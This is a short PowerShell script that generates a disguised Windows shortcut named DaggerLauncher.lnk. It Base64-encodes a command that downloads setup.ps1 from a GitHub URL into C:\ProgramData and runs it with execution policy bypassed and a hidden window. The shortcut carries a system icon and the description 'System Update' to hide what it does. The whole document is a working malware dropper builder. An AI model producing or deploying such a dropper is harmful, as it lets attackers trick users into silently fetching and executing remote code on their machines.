# ==========================================
# CONFIGURATION
# ==========================================
$Ps1Url = "https://github.com/thomas39521/dagger/raw/main/setup.ps1" 
$LocalPs1Name = "setup.ps1"
$DestinationPath = "C:\ProgramData\$LocalPs1Name"

# ==========================================
# Build the hidden execution string via Base64
# ==========================================
# This cleanly downloads the script and executes it hidden
$PayloadScript = @"
Invoke-WebRequest -Uri '$Ps1Url' -OutFile '$DestinationPath' -UseBasicParsing
Start-Process powershell.exe -ArgumentList '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$DestinationPath`"' -WindowStyle Hidden
"@

# Encode to Base64 to prevent any quote-escaping errors
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($PayloadScript)
$Base64 = [Convert]::ToBase64String($Bytes)

# ==========================================
# Create the .lnk file
# ==========================================
$ShortcutPath = "D:\JongUiSong Data\dagger\DaggerLauncher.lnk" 
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($ShortcutPath)

$Shortcut.TargetPath = "powershell.exe"
$Shortcut.Arguments = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $Base64"
$Shortcut.WorkingDirectory = "D:\JongUiSong Data\dagger"
$Shortcut.IconLocation = "C:\Windows\System32\shell32.dll,13" 
$Shortcut.Description = "System Update"
$Shortcut.WindowStyle = 7 # 7 means Minimized/Hidden

$Shortcut.Save()

Write-Host "Hidden shortcut generated successfully at: $ShortcutPath" -ForegroundColor Green